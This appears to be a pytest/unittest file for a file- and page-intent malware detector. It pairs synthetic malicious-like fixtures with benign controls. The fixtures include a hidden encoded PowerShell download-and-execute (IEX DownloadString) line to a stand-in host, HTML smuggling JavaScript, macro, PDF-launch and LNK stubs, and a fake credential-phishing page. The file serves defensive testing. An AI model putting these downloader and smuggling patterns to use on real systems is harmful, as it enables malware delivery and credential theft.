"""File analysis: synthetic fixtures only (no real malware, nothing is executed). Malicious-LIKE files contain the structures the
detector looks for; benign controls are ordinary documents. Run: python -m pytest tests/test_files.py"""
import io, os, sys, unittest, zipfile
from unittest import mock
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from hyper.analysis import files


def zipbytes(entries):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w") as z:
        for n, d in entries.items():
            z.writestr(n, d)
    return b.getvalue()


def run(data, name):
    with mock.patch.object(files, "vt_hash", return_value={"status": "skipped"}):
        return files.analyze(data, name)


OOXML = {"[Content_Types].xml": "<Types/>", "word/document.xml": "<w:document/>"}
CASES = {   # name: (bytes, filename, expected set)
    "docm_macro": (zipbytes(dict(OOXML, **{"word/vbaProject.bin": b"\xd0\xcf\x11\xe0 Auto_Open CreateObject Shell"})), "invoice.docm", {"Dangerous", "Suspicious"}),
    "pdf_js_launch": (b"%PDF-1.4\n1 0 obj<</OpenAction<</S/JavaScript/JS(app.alert(1))>>/Launch>>endobj", "scan.pdf", {"Dangerous", "Suspicious"}),
    "zip_exe": (zipbytes({"invoice.pdf.exe": b"MZ" + b"\x00" * 200}), "docs.zip", {"Dangerous", "Suspicious"}),
    "double_ext": (b"MZ" + b"\x00" * 200, "report.pdf.exe", {"Dangerous", "Suspicious"}),
    "html_password": (b"<html><form><input type='password' name=p></form></html>", "login.html", {"Dangerous", "Suspicious"}),
    "html_smuggling": (b"<html><script>var b=new Blob([Uint8Array.from(atob('AAAA'),c=>c.charCodeAt(0))]);var a=document.createElement('a');"
                       b"a.href=URL.createObjectURL(b);a.download='x.iso';a.click();</script></html>", "view.html", {"Dangerous", "Suspicious"}),
    "ps_downloader": (b"powershell -nop -w hidden -enc " + b"QUJD" * 20 + b"\nIEX (New-Object Net.WebClient).DownloadString('http://x.test/a')", "run.ps1", {"Dangerous", "Suspicious"}),
    "svg_script": (b"<svg xmlns='http://www.w3.org/2000/svg' onload='alert(1)'><script>fetch('http://x.test')</script></svg>", "logo.svg", {"Dangerous", "Suspicious"}),
    "lnk_ps": (b"L\x00\x00\x00" + "powershell -c calc".encode("utf-16-le"), "doc.lnk", {"Dangerous", "Suspicious"}),
}
BENIGN = {
    "plain_text": (b"Meeting notes for Monday.\nBring the report.\n", "notes.txt"),
    "clean_docx": (zipbytes(dict(OOXML)), "essay.docx"),
    "clean_pdf": (b"%PDF-1.4\n1 0 obj<</Type/Catalog>>endobj\ntrailer<</Root 1 0 R>>", "paper.pdf"),
    "clean_zip": (zipbytes({"a.txt": "hello", "b/c.csv": "1,2,3"}), "data.zip"),
    "png": (b"\x89PNG\r\n\x1a\n" + b"\x00" * 100, "pic.png"),
    "html_page": (b"<html><body><h1>Hello</h1><p>About us</p></body></html>", "about.html"),
    "svg_clean": (b"<svg xmlns='http://www.w3.org/2000/svg'><circle r='5'/></svg>", "icon.svg"),
    "py_script": (b"import os\nprint(os.getcwd())\n", "tool.py"),
}


class FileAnalysis(unittest.TestCase):
    def test_malicious_like_are_flagged(self):
        for k, (data, name, ok) in CASES.items():
            self.assertIn(run(data, name)["verdict"], ok, k)

    def test_benign_are_not_flagged(self):
        for k, (data, name) in BENIGN.items():
            self.assertNotIn(run(data, name)["verdict"], ("Dangerous", "Suspicious"), k)

    def test_uninspectable_is_not_safe(self):
        self.assertEqual(run(b"7z\xbc\xaf\x27\x1c" + b"\x00" * 64, "stuff.7z")["verdict"], "Unknown")
        self.assertEqual(run(b"\x00\x01\x02\x03" * 40, "blob.dat")["verdict"], "Unknown")


if __name__ == "__main__":
    unittest.main()


class IntentRules(unittest.TestCase):
    def _a(self, title, text, url="https://x.example/"):
        from hyper.analysis import intent
        return {l["key"] for l in intent.analyze(url, {"evidence": []}, {"status": "ok", "facts": {"title": title}, "page_text": text})["labels"]}

    def test_prize_and_download_lures(self):
        self.assertIn("scam_other", self._a("Hadiah Shopee", "SELAMAT kepada para pemenang undian resmi"))
        self.assertIn("malware_delivery", self._a("DLSS Extension", "Download the launcher and install it now"))

    def test_plain_words_do_not_match_inside_other_words(self):
        self.assertNotIn("banking_fraud", self._a("Bankruptcy law firm", "our lawyers handle bankruptcy cases"))


class IntentOvr(unittest.TestCase):
    def test_only_gate_passing_models_load_and_credential_page_is_labelled(self):
        from hyper.analysis import intent
        self.assertEqual(sorted(intent._ovr()), ["credential_theft", "financial_theft"])      # malware_scam failed its gate -> not used
        c = {"status": "ok", "page_text": "Sign in to your account. Enter your email and password to continue. Verify your Microsoft 365 login",
             "facts": {"title": "Microsoft sign in", "password_fields": 1, "email_fields": 1, "inputs": 2}}
        o = intent.assess(intent.analyze("http://evil-login.example/office", {"evidence": []}, c), "Dangerous")
        self.assertIn("credential_theft", [l["key"] for l in o["labels"]])
        self.assertTrue(o["ovr"]["credential_theft"]["hit"])
        self.assertEqual(intent.assess(intent.analyze("http://x.example/", {"evidence": []}, c), "Safe")["labels"], [])      # Safe verdict -> no intent shown
